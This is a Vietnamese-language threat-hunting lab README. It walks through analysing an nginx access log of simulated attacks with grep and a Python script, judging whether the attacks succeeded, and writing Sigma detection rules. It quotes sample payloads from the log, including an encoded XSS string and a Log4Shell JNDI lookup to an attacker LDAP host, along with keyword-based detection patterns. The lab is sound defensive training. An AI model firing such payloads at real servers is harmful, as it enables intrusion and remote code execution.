# Lab 03 — Săn dấu hiệu tấn công trong log web và viết luật Sigma

## Lab này để làm gì

Không phải lúc nào cũng có SIEM hay IDS dựng sẵn. Nhiều khi analyst chỉ được đưa một file log và câu hỏi
"máy này có bị tấn công không?". Lab này luyện đúng việc đó:

1. đọc file `access.log` của nginx (định dạng `combined`);
2. đặt câu hỏi săn tìm (threat hunting), trả lời bằng `grep` trước, rồi bằng một script Python nhỏ;
3. biến những gì tìm được thành **luật Sigma**, một định dạng luật chung có thể chuyển sang truy vấn của
   Splunk, Elastic, Wazuh...;
4. tập kết luận cho đúng: request tấn công trả về 200 có phải là đã bị khai thác không?

## Trong thư mục có gì

| Đường dẫn | Là gì |
|---|---|
| `data/access.log` | log nginx của web01 khi chạy kịch bản tấn công ở [lab 01](../lab-01-wazuh-siem/), 66 dòng |
| `scripts/hunt.py` | script săn tìm, chỉ dùng thư viện chuẩn của Python |
| `results/hunt_report.md` | báo cáo săn tìm của lần chạy đã lưu |
| `sigma/*.yml` | 4 luật Sigma mình viết |
| `results/splunk_queries.md` | truy vấn Splunk sinh từ 4 luật Sigma |

## Cần chuẩn bị

Chỉ cần Python 3. Muốn chuyển luật Sigma sang Splunk thì cài thêm `sigma-cli`.

## Các bước làm

### Bước 1. Hiểu một dòng log

```
172.22.0.2 - - [03/Dec/2026:20:59:59 +0000] "GET /search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E HTTP/1.1" 404 162 "-" "curl/8.5.0"
```

| Phần | Ý nghĩa |
|---|---|
| `172.22.0.2` | IP gửi request |
| `[03/Dec/2026:20:59:59 +0000]` | thời điểm |
| `GET /search?q=...` | phương thức và đường dẫn. `%3C` là `<`, `%3E` là `>`: đây là `<script>` bị mã hoá URL |
| `404` | mã trả về: không tìm thấy |
| `162` | số byte trả về |
| `"curl/8.5.0"` | User-Agent: chương trình gửi request |

### Bước 2. Săn bằng tay trước

```bash
cd lab-03-web-log-hunting
awk '{print $1}' data/access.log | sort | uniq -c | sort -rn          # IP nào gửi nhiều nhất
awk '{print $9}' data/access.log | sort | uniq -c                    # tỉ lệ mã trả về
grep -i "nikto\|sqlmap\|nmap" data/access.log | wc -l                # công cụ quét
awk '{print $7}' data/access.log | grep -iE "union|select|script|etc/passwd|jndi"   # payload trong URL
grep '" 200 ' data/access.log                                        # request nào thành công
```

Lệnh payload chỉ xét cột URL (`$7`). Tìm trên cả dòng sẽ dính nhầm 8 request của nmap, vì User-Agent của nó
là "Nmap **Script**ing Engine".

Làm tay trước giúp mình hiểu script sẽ làm gì, và biết khi nào script bỏ sót.

### Bước 3. Chạy script

```bash
python scripts/hunt.py data/access.log --out results/hunt_report.md
```

Script đọc từng dòng, **giải mã URL hai lần** (để bắt cả payload mã hoá kép), rồi trả lời 4 câu hỏi:

1. IP nào gửi nhiều request và nhiều lỗi nhất?
2. User-Agent nào là công cụ quét?
3. URL nào chứa payload tấn công, thuộc loại gì, gắn kỹ thuật MITRE nào?
4. Request tấn công nào được trả 200, cần kiểm tra kỹ?

### Bước 4. Đọc kết quả

66 request, tất cả từ một IP `172.22.0.2`. 56 request trả 404, 10 request trả 200. User-Agent lộ rõ
Nikto (40 request) và Nmap Scripting Engine (8 request).

| Loại payload | Số request | MITRE |
|---|---|---|
| Dò file nhạy cảm (`.env`, `.git`, `wp-login.php`...) | 16 | T1595.003 |
| SQL Injection | 4 | T1190 |
| Cross-Site Scripting | 2 | T1059.007 |
| Path Traversal / LFI | 2 | T1083 |
| Log4Shell | 2 | T1190 |

Chi tiết từng dòng: [results/hunt_report.md](results/hunt_report.md).

### Bước 5. Kết luận cho đúng

Hai request Log4Shell `/?x=${jndi:ldap://kali:1389/a}` trả **200**. Nhìn vội dễ kết luận "đã bị khai
thác", nhưng:

- web01 chạy nginx phục vụ trang tĩnh, không có Java hay Log4j. nginx bỏ qua tham số lạ và trả trang chủ;
- kích thước trả về 615 byte, đúng bằng trang chủ bình thường.

Vậy đây là **thử khai thác, không thành công**. Muốn chắc chắn thì kiểm tra thêm: máy chủ có kết nối ra
`kali:1389` (LDAP) không, và phía sau có ứng dụng Java nào ghi log tham số này không. Mọi SQLi, XSS,
traversal đều trả 404 nên cũng chưa thành công.

### Bước 6. Viết luật Sigma

Luật SQLi trong `sigma/web_sqli_union.yml`:

```yaml
logsource:
    category: webserver
detection:
    selection:
        cs-uri-query|contains|all:
            - 'union'
            - 'select'
    condition: selection
falsepositives:
    - Trang tìm kiếm mà người dùng gõ hai từ này
level: high
```

| File | Phát hiện |
|---|---|
| `web_sqli_union.yml` | SQL Injection kiểu `UNION SELECT` |
| `web_path_traversal.yml` | path traversal tới file hệ thống, cả dạng mã hoá |
| `web_log4shell.yml` | chuỗi `${jndi:` và dạng mã hoá URL |
| `web_scanner_useragent.yml` | User-Agent của Nikto, sqlmap, gobuster, ffuf, Nuclei |

Chuyển sang Splunk:

```bash
pip install sigma-cli
sigma plugin install splunk
sigma convert -t splunk --without-pipeline sigma/web_sqli_union.yml
```

Kết quả đã lưu trong [results/splunk_queries.md](results/splunk_queries.md). Mình mới sinh truy vấn,
chưa chạy thử trên một Splunk thật.

## Hạn chế

- Log chỉ có traffic tấn công, chưa có người dùng thật, nên chưa đo được luật báo nhầm bao nhiêu.
- `access.log` không ghi body của request POST, payload nằm trong body sẽ bị bỏ sót.
- Luật `union` + `select` dễ báo nhầm với trang tìm kiếm; luật User-Agent bị qua mặt dễ dàng vì kẻ tấn
  công tự đổi được User-Agent.
